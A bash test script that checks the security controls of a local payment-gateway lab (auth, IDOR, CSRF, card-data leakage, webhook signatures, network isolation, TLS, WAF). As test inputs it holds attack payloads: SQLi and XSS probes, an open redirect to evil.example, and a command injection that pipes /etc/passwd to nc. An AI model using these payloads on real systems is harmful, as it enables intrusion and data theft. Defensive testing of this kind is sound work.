#!/usr/bin/env bash
# Verifica controles de seguridad del lab (solo contra tu propio entorno local).
set -uo pipefail
cd "$(dirname "$0")/.."
set -a; . ./.env; set +a
B=https://localhost:8443;
curl() { command curl --cacert certs/ca.pem "$@"; }   # CA del laboratorio
 pass=0; fail=0
ok()  { echo "  PASS  $1"; pass=$((pass+1)); }
bad() { echo "  FAIL  $1"; fail=$((fail+1)); }
chk() { [ "$2" = "$3" ] && ok "$1" || bad "$1 (esperado $3, obtenido $2)"; }
j() { python3 -I -c "import sys,json; print(json.load(sys.stdin).get('$1',''))"; }
new() { curl -s -X POST $B/v1/sessions -H "Authorization: Bearer $MERCHANT_1_KEY" -H "Idempotency-Key: $1" -H 'Content-Type: application/json' \
  -d "{\"reference\":\"$2\",\"amount\":${3:-10000},\"currency\":\"COP\",\"return_url\":\"${4:-http://merchantsim:9200/return/1}\"}"; }

echo "== Autenticacion y acceso"
chk "sin credenciales -> 401" "$(curl -s -o /dev/null -w %{http_code} -X POST $B/v1/sessions)" 401
chk "clave falsa -> 401" "$(curl -s -o /dev/null -w %{http_code} -X POST $B/v1/sessions -H 'Authorization: Bearer lab_sk_deadbeef_00000000000000000000000000000000')" 401
R=$(new "smoke-$RANDOM$RANDOM" ORD-SMOKE); SID=$(echo "$R" | j id)
[ -n "$SID" ] && ok "crea sesion con clave valida ($SID)" || bad "crear sesion: $R"
chk "comercio 2 consulta sesion de comercio 1 (IDOR) -> 404" "$(curl -s -o /dev/null -w %{http_code} $B/v1/sessions/$SID -H "Authorization: Bearer $MERCHANT_2_KEY")" 404
chk "dueno consulta su sesion -> 200" "$(curl -s -o /dev/null -w %{http_code} $B/v1/sessions/$SID -H "Authorization: Bearer $MERCHANT_1_KEY")" 200
chk "ID secuencial/adivinable? prefijo ses_ + 26 base32" "$(echo $SID | grep -cE '^ses_[a-z2-7]{26}$')" 1

echo "== Idempotencia y validacion"
K="idem-$RANDOM$RANDOM"; A=$(new $K ORD-I 10000 | j id); Bq=$(new $K ORD-I 10000 | j id)
chk "misma clave y cuerpo -> misma sesion" "$A" "$Bq"
chk "misma clave, otro cuerpo -> 409" "$(curl -s -o /dev/null -w %{http_code} -X POST $B/v1/sessions -H "Authorization: Bearer $MERCHANT_1_KEY" -H "Idempotency-Key: $K" -H 'Content-Type: application/json' -d '{"reference":"X","amount":999,"currency":"COP","return_url":"http://merchantsim:9200/return/1"}')" 409
chk "sin Idempotency-Key -> 422" "$(curl -s -o /dev/null -w %{http_code} -X POST $B/v1/sessions -H "Authorization: Bearer $MERCHANT_1_KEY" -H 'Content-Type: application/json' -d '{"reference":"X","amount":1,"currency":"COP","return_url":"http://merchantsim:9200/r"}')" 422
chk "return_url a host no registrado (open redirect) -> 422" "$(new "o-$RANDOM$RANDOM" X 100 http://evil.example/steal | j error | grep -c invalid_return_url)" 1
chk "monto negativo -> 422" "$(curl -s -o /dev/null -w %{http_code} -X POST $B/v1/sessions -H "Authorization: Bearer $MERCHANT_1_KEY" -H "Idempotency-Key: n$RANDOM$RANDOM" -H 'Content-Type: application/json' -d '{"reference":"X","amount":-5,"currency":"COP","return_url":"http://merchantsim:9200/r"}')" 422

echo "== Checkout alojado"
CU=$(echo "$R" | j checkout_url); P=${CU#https://localhost:8443}
chk "checkout con token valido -> 200" "$(curl -s -o /dev/null -w %{http_code} "$B$P")" 200
chk "checkout con token manipulado -> sin formulario" "$(curl -s "$B${P%?t=*}?t=0000" | grep -c 'name="pan"')" 0
H=$(curl -s -D- -o /dev/null "$B$P")
for h in x-frame-options content-security-policy x-content-type-options referrer-policy cache-control; do
  echo "$H" | grep -qi "^$h:" && ok "cabecera $h presente" || bad "cabecera $h ausente"; done
chk "POST sin CSRF -> rechazado" "$(curl -s -X POST "$B${P%%\?*}/pay?t=${P#*t=}" -d 'pan=4242424242424242&exp=12/30&cvv=123&name=x&_csrf=falso' | grep -c 'Solicitud no valida')" 1
chk "actuator no expuesto en el borde -> 404" "$(curl -s -o /dev/null -w %{http_code} $B/actuator/health)" 404

echo "== Datos de tarjeta"
if docker compose exec -T db psql -U "$POSTGRES_USER" -d paylab -tAc "select count(*) from card_tokens where pan_enc like '%4242%'" >/dev/null 2>&1; then
  chk "PAN no aparece en claro en la base" "$(docker compose exec -T db psql -U "$POSTGRES_USER" -d paylab -tAc "select count(*) from card_tokens where pan_enc like '%4242424242%'" | tr -d '\r')" 0
  chk "no existe columna cvv" "$(docker compose exec -T db psql -U "$POSTGRES_USER" -d paylab -tAc "select count(*) from information_schema.columns where column_name ilike '%cvv%' or column_name ilike '%cvc%'" | tr -d '\r')" 0
fi
LOGS="$(docker compose logs --no-log-prefix core acquirer issuer merchantsim edge 2>&1; cat logs/*.json logs/*.log 2>/dev/null)"
for pan in 4242424242424242 4000000000000002 4000002500003155; do
  echo "$LOGS" | grep -q "$pan" && bad "PAN completo $pan aparece en logs" || ok "PAN $pan no aparece en logs"; done
[ -n "${ISSUER_CONTROL_TOKEN:-}" ] && echo "$LOGS" | grep -qF "$ISSUER_CONTROL_TOKEN" && bad "token de control del emisor en logs" || ok "token de control del emisor no aparece en logs"
echo "$LOGS" | grep -qE "lab_sk_[0-9a-f]{8}_[0-9a-f]{16}|lab_whsec_" && bad "secreto de comercio en logs" || ok "claves y secretos no aparecen en logs"

echo "== Webhooks (falsificacion)"
FORGE=$(docker run --rm --network paylab_app curlimages/curl -s -o /dev/null -w %{http_code} -X POST http://merchantsim:9200/webhooks/1 \
  -H 'Content-Type: application/json' -H 'Lab-Event-Id: evt_forjado' -H "Lab-Signature: t=$(date +%s),v1=$(printf 'a%.0s' {1..64})" \
  -d '{"id":"evt_forjado","type":"payment.approved","data":{"session_id":"ses_x","status":"APPROVED"}}' 2>/dev/null)
chk "webhook con firma falsa -> 401" "$FORGE" 401
echo "== Emisor ISO 8583 (aislamiento y cadena de punta a punta)"
IID=$(docker compose ps -q issuer 2>/dev/null | head -1)
if [ -z "$IID" ]; then bad "el servicio issuer no esta en ejecucion"; else
  PROJ=$(docker inspect -f '{{index .Config.Labels "com.docker.compose.project"}}' "$IID")
  chk "emisor sin puertos publicados al host" "$(docker port "$IID" 2>/dev/null | grep -c .)" 0
  for p in 9300 9301; do (exec 3<>/dev/tcp/127.0.0.1/$p) 2>/dev/null && bad "emisor accesible desde el host en :$p" || ok "emisor NO accesible desde el host en :$p"; done
  docker compose exec -T edge wget -q -T 3 -O /dev/null http://issuer:9301/issuer/config >/dev/null 2>&1 && bad "emisor accesible desde edge (control)" || ok "emisor NO accesible desde edge (control :9301)"
  docker compose exec -T edge wget -q -T 3 -O /dev/null http://issuer:9300/ >/dev/null 2>&1; [ -z "$(docker compose exec -T edge getent hosts issuer 2>/dev/null)" ] && ok "edge ni siquiera resuelve el nombre issuer" || bad "edge resuelve issuer (comparte red)"
  chk "control del emisor NO accesible desde cde (adquirente)" "$(docker run --rm --network ${PROJ}_cde curlimages/curl -s -m 3 -o /dev/null -w %{http_code} http://issuer:9301/issuer/config 2>/dev/null)" 000
  chk "control sin token (desde mgmt) -> 401" "$(docker run --rm --network ${PROJ}_mgmt curlimages/curl -s -m 5 -o /dev/null -w %{http_code} http://issuer-ctl:9301/issuer/config 2>/dev/null)" 401
  if [ -n "${ISSUER_CONTROL_TOKEN:-}" ]; then
    chk "control con token (desde mgmt) -> 200" "$(docker run --rm --network ${PROJ}_mgmt curlimages/curl -s -m 5 -o /dev/null -w %{http_code} -H "Authorization: Bearer $ISSUER_CONTROL_TOKEN" http://issuer-ctl:9301/issuer/config 2>/dev/null)" 200
  else bad "ISSUER_CONTROL_TOKEN ausente en .env (ejecuta scripts/init-env.sh --update)"; fi
  N0=$(docker compose logs --no-log-prefix issuer 2>&1 | grep -c '"event":"iso_request"')
  R2=$(new "e2e-$RANDOM$RANDOM" ORD-ISO 12345); S2=$(echo "$R2" | j id); CU2=$(echo "$R2" | j checkout_url); P2="/${CU2#*://*/}"; CJ=$(mktemp)
  PG=$(curl -s -c "$CJ" "$B$P2"); ACT=$(echo "$PG" | grep -o 'action="[^"]*/pay[^"]*"' | head -1 | sed 's/^action="//;s/"$//'); CSRF=$(echo "$PG" | grep -o 'name="_csrf" value="[^"]*"' | head -1 | sed 's/.*value="//;s/"$//')
  curl -s -b "$CJ" -c "$CJ" -o /dev/null -X POST "$B$ACT" --data-urlencode "_csrf=$CSRF" --data-urlencode pan=4242424242424242 --data-urlencode exp=12/30 --data-urlencode cvv=123 --data-urlencode name=Lab; rm -f "$CJ"
  sleep 1
  chk "pago de punta a punta: sesion APPROVED" "$(curl -s $B/v1/sessions/$S2 -H "Authorization: Bearer $MERCHANT_1_KEY" | j status)" APPROVED
  NEW=$(docker compose logs --no-log-prefix issuer 2>&1 | grep '"event":"iso_request"' | tail -n +$((N0+1)))
  echo "$NEW" | grep -q '"mti":"0200".*"response_code":"00"' && ok "la autorizacion paso por el emisor (0200 -> 00, ISO 8583)" || bad "el emisor no registro la autorizacion"
fi
echo "== TLS y WAF (entrada publica)"
chk "TLS 1.3 -> 200" "$(curl -s -o /dev/null -w %{http_code} --tlsv1.3 $B/healthz)" 200
curl -s -o /dev/null --tls-max 1.1 $B/healthz 2>/dev/null; [ $? -ne 0 ] && ok "TLS 1.1 rechazado" || bad "TLS 1.1 rechazado"
chk "HTTP redirige a HTTPS (308)" "$(command curl -s -o /dev/null -w %{http_code} http://localhost:8080/v1/sessions)" 308
chk "SQLi -> 403 (WAF)" "$(curl -s -o /dev/null -w %{http_code} "$B/v1/sessions/x?id=1%27%20OR%20%271%27=%271")" 403
chk "XSS -> 403 (WAF)" "$(curl -s -o /dev/null -w %{http_code} "$B/v1/sessions/x?q=%3Cscript%3Ealert(1)%3C/script%3E")" 403
chk "escaner conocido (User-Agent) -> 403" "$(curl -s -o /dev/null -w %{http_code} -A 'sqlmap/1.7' $B/v1/sessions/x)" 403
chk "inyeccion de comandos en el cuerpo -> 403" "$(curl -s -o /dev/null -w %{http_code} -X POST -H 'Content-Type: application/json' -d '{"reference":"; cat /etc/passwd | nc 1.2.3.4 80"}' $B/v1/sessions)" 403
chk "TRACE -> 405" "$(curl -s -o /dev/null -w %{http_code} -X TRACE $B/v1/sessions/x)" 405
chk "sin cabecera Server" "$(curl -sI $B/healthz | grep -ci '^server:')" 0
curl -s -o /dev/null -H 'X-Forwarded-For: 1.2.3.4' $B/healthz; sleep 1
chk "X-Forwarded-For falso no se acepta (el edge registra la IP real)" "$(tail -n 5 logs/edge-access.json | grep -c '"src_ip":"1.2.3.4"')" 0

echo; echo "Resultado: $pass OK, $fail fallos"; [ $fail -eq 0 ]
